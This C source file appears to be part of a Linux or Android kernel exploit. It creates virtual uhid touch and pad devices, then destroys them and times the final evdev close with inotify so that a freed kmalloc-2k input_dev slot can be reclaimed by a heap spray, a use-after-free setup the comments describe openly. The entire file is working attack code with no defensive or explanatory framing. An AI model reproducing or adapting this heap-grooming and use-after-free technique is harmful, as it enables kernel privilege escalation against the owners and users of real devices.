#define _GNU_SOURCE
#include "pair.h"
#include "anchor.h"
#include "uhid.h"

#include <sys/inotify.h>

#define KOZ_PAIR_PHYS "kozpair/31"

/* Watch the touch evdev inode: InputReader is the other holder, and its
 * close tells us when our own close becomes the last reference and the
 * kfree happens on this CPU. */
static int koz_watch_open(const char *path) {
    int fd = inotify_init1(IN_NONBLOCK | IN_CLOEXEC);

    if (fd < 0)
        return -1;
    if (inotify_add_watch(fd, path, IN_CLOSE_WRITE | IN_CLOSE_NOWRITE) < 0) {
        close(fd);
        return -1;
    }
    return fd;
}

static int koz_watch_wait(int fd, int timeout_ms) {
    char buf[4096];
    long long end = koz_now_ms() + timeout_ms;

    while (koz_now_ms() < end) {
        ssize_t n;

        if (fd < 0) {
            usleep((useconds_t)timeout_ms * 1000);
            return 0;
        }
        n = read(fd, buf, sizeof(buf));
        if (n > 0) {
            for (ssize_t o = 0; o + (ssize_t)sizeof(struct inotify_event) <= n;) {
                struct inotify_event *e = (struct inotify_event *)(buf + o);

                if (e->mask & (IN_CLOSE_WRITE | IN_CLOSE_NOWRITE))
                    return 1;
                o += sizeof(struct inotify_event) + e->len;
            }
        } else if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
        } else if (n < 0 && errno == EINTR) {
            continue;
        } else {
            break;
        }
    }
    return 0;
}

/* Nothing may log or allocate between the last close(evfd) below and the
 * caller's spray: that close is what kfree()s the kmalloc-2k input_dev,
 * and any 2k allocation in between would steal the slot we are about to
 * reclaim.  Every status line is therefore printed before it. */
int koz_pair_uaf(int *pad_out) {
    char old[KOZ_MAX_EV][16], node[64];
    int nold, tfd = -1, pfd = -1, evfd = -1, ifd = -1;

    node[0] = 0;
    nold = koz_event_snapshot(old);
    tfd = koz_uhid_open();
    if (tfd < 0)
        goto fail;
    if (koz_uhid_create_touch(tfd) < 0)
        goto fail;
    if (!koz_uhid_wait_start(tfd, koz_now_ms() + 2000))
        goto fail;

    for (int t = 0; t < 40 && !node[0]; t++) {
        (void)koz_uhid_pump(tfd);
        if (koz_event_find_new(old, nold, KOZ_PAIR_PHYS, "Finger", node,
                               sizeof(node)) != 0)
            usleep(50000);
    }
    if (!node[0])
        goto fail;
    evfd = open(node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (evfd < 0)
        goto fail;
    ifd = koz_watch_open(node);

    pfd = koz_uhid_open();
    if (pfd < 0)
        goto fail;
    if (koz_uhid_create_pad(pfd) < 0)
        goto fail;
    if (!koz_uhid_wait_start(pfd, koz_now_ms() + 2000))
        goto fail;
    for (int t = 0; t < 10; t++) {
        (void)koz_uhid_pump(pfd);
        usleep(20000);
    }

    /* Teardown: the uhid destroy unregisters the input devices.  Wait
     * for InputReader's close on the evdev inode, then close ours: that
     * is the last reference and the kfree happens on this CPU. */
    KOZ_LOG("[pair] touch node=%s watch=%d", node, ifd);
    koz_uhid_destroy(tfd);
    close(tfd);
    tfd = -1;
    {
        int ev = koz_watch_wait(ifd, 800);

        if (ifd >= 0)
            close(ifd);
        ifd = -1;
        KOZ_LOG("[pair] watch ev=%d", ev);
    }
    close(evfd);            /* the freed slot is now on this CPU */
    evfd = -1;

    *pad_out = pfd;
    return 0;

fail:
    KOZ_LOG("[-] pair setup failed at %s", node);
    if (ifd >= 0)
        close(ifd);
    if (evfd >= 0)
        close(evfd);
    if (tfd >= 0) {
        koz_uhid_destroy(tfd);
        close(tfd);
    }
    if (pfd >= 0) {
        koz_uhid_destroy(pfd);
        close(pfd);
    }
    return -1;
}
